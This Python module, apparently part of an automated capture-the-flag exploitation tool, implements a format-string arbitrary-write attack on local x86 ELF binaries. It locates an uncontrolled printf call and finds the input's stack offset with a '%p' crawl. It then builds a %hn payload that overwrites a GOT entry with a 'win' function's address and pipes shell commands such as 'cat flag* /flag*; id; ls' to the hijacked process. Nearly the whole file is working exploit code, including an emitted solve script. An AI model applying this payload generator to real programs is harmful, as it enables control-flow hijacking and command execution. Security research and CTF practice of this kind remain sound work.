"""Format-string arbitrary write.

Finds an uncontrolled printf-family format argument with the same detectors the
pie_probe recon uses (pie_leak.find_fmt_sink, falling back to
strat_fmt._find_uncontrolled_printf - both read-only), then runs a local
two-phase solve: a stack crawl pins the positional slot of the input buffer,
and a %hn chunk write (pure core, inlined into the emitted script) redirects a
GOT slot at a win function before shell commands reach the flag oracle.

Honest limits: PIE images need a runtime base leak before any write address is
known (recon only this phase), and targets without a win function or a
hijackable GOT slot decline with the reason text. The stack family owns
overflow sinks, so the registry gate only fires on binaries without one.
"""

from __future__ import annotations

import json
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_rop_syscall import _DEFAULT_PATTERN
from triage_web.autopwn.strat_srop import is_pie

# GOT slot to hijack, in preference order: something called after the sink
# returns (exit on checkers, puts/printf on loopers) so the redirect fires.
_GOT_PREFS = ("exit", "puts", "printf", "fflush", "strlen", "memset", "read")
FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")
CMDS = b"cat flag* /flag* 2>/dev/null; id; ls\n"


# ---------------------------------------------------------------------------
# pure payload core: (fmt_arg_offset, {addr: value}, bits) -> bytes
# ---------------------------------------------------------------------------


def write_chunks(addr: int, value: int, bits: int) -> list[tuple[int, int]]:
    """(chunk_addr, 16-bit count) pairs for one little-endian word write.

    64-bit words become four %hn chunks (16 bits each), 32-bit words two.
    """
    word = 8 if bits >= 64 else 4
    return [(addr + 2 * i, (value >> (16 * i)) & 0xFFFF) for i in range(word // 2)]


def build_write_payload(fmt_arg_offset: int, writes: dict[int, int], bits: int = 64) -> bytes:
    """Format-string bytes that write every (addr, value) pair with %hn chunks.

    fmt_arg_offset is the positional index of the attacker-controlled format
    string itself (the classic leaked ``%6$p`` slot); the payload lays the
    format text into consecutive stack slots from there, then the chunk
    addresses right after it, so address slot k lands at positional argument
    fmt_arg_offset + words + k. Counts are emitted ascending so the
    printed-character total never decreases. Raises ValueError if the format
    text and its address block cannot agree on a slot layout (the fixed-point
    loop converges in a handful of rounds for realistic offsets).
    """
    if fmt_arg_offset < 1:
        raise ValueError("fmt_arg_offset must be >= 1")
    if bits not in (32, 64):
        raise ValueError("bits must be 32 or 64")
    chunks: list[tuple[int, int]] = []
    for addr, value in sorted(writes.items()):
        chunks.extend(write_chunks(addr, value, bits))
    chunks.sort(key=lambda c: c[1])
    word = bits // 8

    skip = 0
    for _ in range(32):
        printed = 0
        parts: list[str] = []
        for i, (_, count) in enumerate(chunks):
            delta = (count - printed) % 0x10000
            if delta:
                parts.append(f"%{delta}c")
            parts.append(f"%{fmt_arg_offset + skip + i}$hn")
            printed = (printed + delta) % 0x10000
        fmt = "".join(parts).encode()
        words = (len(fmt) + word - 1) // word
        if words < skip:
            words = skip  # pragma: no cover - defensive clamp: arg indices grow with skip so the text never shrinks
        if words == skip:
            break
        skip = words
    else:
        # the fixed point converges in a few passes for any real offset; guard only
        raise ValueError("write layout did not converge")  # pragma: no cover

    pad = words * word - len(fmt)
    tail = b"".join(a.to_bytes(word, "little") for a, _ in chunks)
    return fmt + b"A" * pad + tail


# ---------------------------------------------------------------------------
# recon helpers
# ---------------------------------------------------------------------------


def find_fmt_sink_site(ldr, disasm, imports: set[str]) -> int | None:
    """Uncontrolled-format sink address, via the pie_probe detector chain.

    pie_leak.find_fmt_sink sweeps PIE-style; strat_fmt._find_uncontrolled_printf
    is the call-site fallback. Both read-only, loader closed by the caller.
    """
    from triage_web.autopwn import pie_leak, strat_fmt

    site = pie_leak.find_fmt_sink(ldr, disasm, imports)
    if site is None:
        site = strat_fmt._find_uncontrolled_printf(ldr, disasm, [])
    return site


def pick_got_target(slots: dict[str, int]) -> tuple[int, str] | None:
    """(slot addr, name) of the first preferred import with a GOT entry."""
    for name in _GOT_PREFS:
        if name in slots:
            return slots[name], name
    return None


# ---------------------------------------------------------------------------
# solve
# ---------------------------------------------------------------------------


@dataclass
class FmtWriteResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    fmt_site: int | None = None
    offset: int | None = None
    script: str = ""


_SCRIPT_IMPORTS = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
def attempt(payload):
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(OUT, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(payload)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(CMDS)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(OUT, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def build_payload(off):
    # pure write core, inlined: %hn chunks per 16 bits, counts ascending so the
    # printed-character total never decreases; addresses land in the slots
    # right behind the format text.
    chunks = []
    for i in range(BITS // 16):
        chunks.append((GOT + 2 * i, (WIN >> (16 * i)) & 0xFFFF))
    chunks.sort(key=lambda c: c[1])
    word = BITS // 8
    skip = 0
    for _ in range(32):
        printed = 0
        parts = []
        for i, (_, count) in enumerate(chunks):
            delta = (count - printed) % 0x10000
            if delta:
                parts.append("%" + str(delta) + "c")
            parts.append("%" + str(off + skip + i) + "$hn")
            printed = (printed + delta) % 0x10000
        fmt = "".join(parts).encode()
        words = (len(fmt) + word - 1) // word
        if words < skip:
            words = skip
        if words == skip:
            break
        skip = words
    else:
        return None
    tail = b"".join(a.to_bytes(word, "little") for a, _ in chunks)
    return fmt + b"A" * (words * word - len(fmt)) + tail


def find_offset():
    # stack crawl: the first %p that prints the 8-marker qword pins the input
    # buffer's positional slot (the i-th %p prints argument 6 + i).
    out = attempt(b"AAAAAAAA" + b"%p." * 24)
    text = out.decode("utf-8", "replace")
    if text:
        sys.stdout.write(text)
        sys.stdout.flush()
    for k, v in enumerate(re.findall(r"0x[0-9a-fA-F]+", text)):
        if int(v, 16) % (1 << BITS) == int("41" * (BITS // 8), 16):
            return 6 + k
    return None


off = find_offset()
if off is None:
    sys.stdout.write("FMTW-NOOFF\\n")
else:
    payload = build_payload(off)
    if payload is None:
        sys.stdout.write("FMTW-NOFMT\\n")
    else:
        out = attempt(payload)
        text = out.decode("utf-8", "replace")
        if text:
            sys.stdout.write(text)
            sys.stdout.flush()
        m = re.search(PATTERN, text)
        if m:
            sys.stdout.write("FMTW-HIT " + json.dumps({"offset": off, "flag": m.group(0)}) + "\\n")
        else:
            sys.stdout.write("FMTW-MISS\\n")
"""


def _build_script(exe: str, work: str, pattern: str, got: int, win: int, bits: int, budget: float) -> str:
    head = [
        _SCRIPT_IMPORTS,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        f"GOT = {got:#x}",
        f"WIN = {win:#x}",
        f"BITS = {bits}",
        f"CMDS = {CMDS!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='fmtwout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


def _needs_retry(out: bytes, proc) -> bool:
    """True when the run crashed before printing any verdict marker: a printed
    marker is the verdict (deterministic, never retried); no marker at all can
    be a transient spawn or IO failure."""
    text = out.decode("utf-8", "replace")
    if "FMTW-MISS" in text or "FMTW-HIT" in text or "FMTW-NOOFF" in text or "FMTW-NOFMT" in text:
        return False
    return proc.runnable and not proc.timed_out


def solve_fmt_write(
    path: str,
    *,
    flag_pattern: str | None = None,
    timeout: float = 60.0,
) -> FmtWriteResult:
    res = FmtWriteResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        res.reason = f"unreadable target: {exc}"
        return res
    if raw[:4] != b"\x7fELF":
        res.reason = "not an ELF image"
        return res
    if raw[4] == 2:
        bits = 64
        want_machine = 62
    elif raw[4] == 1:
        bits = 32
        want_machine = 3
    else:
        res.reason = "not a 32/64-bit little-endian x86 ELF"
        return res
    e_machine = struct.unpack_from("<H", raw, 0x12)[0]
    if e_machine != want_machine:
        res.reason = f"unsupported machine for fmt_write: e_machine={e_machine}"
        return res

    from triage_web.loader import BinaryLoader

    try:
        ldr = BinaryLoader(path)
    except Exception as exc:
        res.reason = f"target did not load: {exc}"
        return res
    try:
        imports = {i["name"].split("@")[0].split("@@")[0] for i in ldr.get_imports()}
        info = ldr.get_info()
        from triage_web.autopwn.strat_fmt import _mk_disasm

        disasm = _mk_disasm(info)
        if disasm is None:
            res.reason = "no disassembler for this arch/bits"
            return res
        res.fmt_site = find_fmt_sink_site(ldr, disasm, imports)
        if res.fmt_site is None:
            res.reason = "no uncontrolled printf sink found"
            return res
        res.log.append(f"fmt sink at {res.fmt_site:#x}")
        from triage_web.autopwn.strat_heap import _got_slots

        slots = _got_slots(ldr)
        target = pick_got_target(slots)
        if target is None:
            res.reason = "no GOT slot to hijack among the preferred imports (exit, puts, printf, ...)"
            return res
        got, got_name = target
        res.log.append(f"got target {got_name}@{got:#x}")
        from triage_web.analysis import has_win_name

        wins = [(addr, name) for name, addr in ldr.get_functions() if addr and has_win_name(name)]
        if not wins:
            res.reason = "no win function in the image to redirect the write to"
            return res
        win, win_name = sorted(wins)[0]
        res.log.append(f"win target {win_name}() at {win:#x}")
    finally:
        ldr.close()

    if is_pie(raw):
        res.reason = (
            "PIE image: the %hn write needs a runtime base leak before the write "
            "addresses are known; recon only this phase"
        )
        return res

    pattern = flag_pattern or _DEFAULT_PATTERN
    staged_dir = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        script = _build_script(exe, work, pattern, got, win, bits, timeout)
        res.script = script
        proc = run_script(script, timeout=timeout)
        out = proc.stdout + proc.stderr
        if _needs_retry(out, proc):
            res.log.append("run output carried no verdict marker; one retry with the same script")
            proc = run_script(script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("FMTW-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        if hits:
            meta = json.loads(hits[-1][9:])
            res.offset = meta.get("offset")
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    elif "FMTW-NOOFF" in out.decode("utf-8", "replace"):
        res.reason = "stack crawl found no slot-aligned input marker: input buffer position unknown"
    elif "FMTW-NOFMT" in out.decode("utf-8", "replace"):
        res.reason = "write layout did not converge for the %hn chunks"
    else:
        res.reason = f"write did not land or produced no flag; output tail: {tail!r}"
    return res
